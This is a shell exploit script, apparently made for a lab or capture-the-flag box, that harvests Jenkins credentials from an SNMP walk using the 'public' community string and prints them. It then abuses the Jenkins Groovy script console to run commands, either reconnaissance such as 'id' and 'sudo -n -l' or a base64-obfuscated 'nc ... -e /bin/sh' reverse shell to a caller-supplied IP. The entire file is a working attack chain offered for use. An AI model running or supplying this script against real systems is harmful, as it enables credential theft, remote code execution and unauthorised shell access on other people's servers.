#!/bin/sh
# Usage: foothold.sh TARGET [WEB_PORT] [SNMP_PORT] [CALLBACK_IP CALLBACK_PORT]
set -eu

target=${1:?usage: foothold.sh TARGET [WEB_PORT] [SNMP_PORT] [CALLBACK_IP CALLBACK_PORT]}
web_port=${2:-8080}
snmp_port=${3:-161}
cookie_jar=$(mktemp)
trap 'rm -f "$cookie_jar"' EXIT

walk=$(snmpwalk -v2c -c public -t 3 -r 1 "udp:$target:$snmp_port" \
    .1.3.6.1.4.1.8072.1.3.2)
jenkins_host=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_HOST=//p' | tail -n 1)
jenkins_user=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_USER=//p' | tail -n 1)
jenkins_pass=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_PASS=//p' | tail -n 1)
[ -n "$jenkins_host" ] && [ -n "$jenkins_user" ] && [ -n "$jenkins_pass" ]

echo "[+] SNMP Jenkins host: $jenkins_host"
echo "[+] SNMP Jenkins user: $jenkins_user"
echo "[+] SNMP Jenkins password: $jenkins_pass"

attempt=0
while ! crumb_json=$(curl -fsS --max-time 3 -c "$cookie_jar" -u "$jenkins_user:$jenkins_pass" \
    -H "Host: $jenkins_host" "http://$target:$web_port/crumbIssuer/api/json" 2>/dev/null); do
    attempt=$((attempt + 1))
    [ "$attempt" -lt 90 ] || { echo "[-] Jenkins did not become ready" >&2; exit 1; }
    sleep 1
done
crumb_field=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumbRequestField":"\([^"]*\)".*/\1/p')
crumb=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumb":"\([^"]*\)".*/\1/p')

if [ "$#" -ge 5 ]; then
    callback_ip=$4
    callback_port=$5
    command="nc $callback_ip $callback_port -e /bin/sh"
    encoded=$(printf '%s' "$command" | base64 | tr -d '\n')
    groovy="def command = new String('$encoded'.decodeBase64()); ['/bin/sh','-c',command].execute(); println('callback started')"
else
    groovy='println(["/bin/sh","-c","id; pwd; sudo -n -l"].execute().text)'
fi

curl -fsS --max-time 15 -u "$jenkins_user:$jenkins_pass" -H "Host: $jenkins_host" \
    -b "$cookie_jar" -H "$crumb_field: $crumb" --data-urlencode "script=$groovy" \
    "http://$target:$web_port/scriptText"
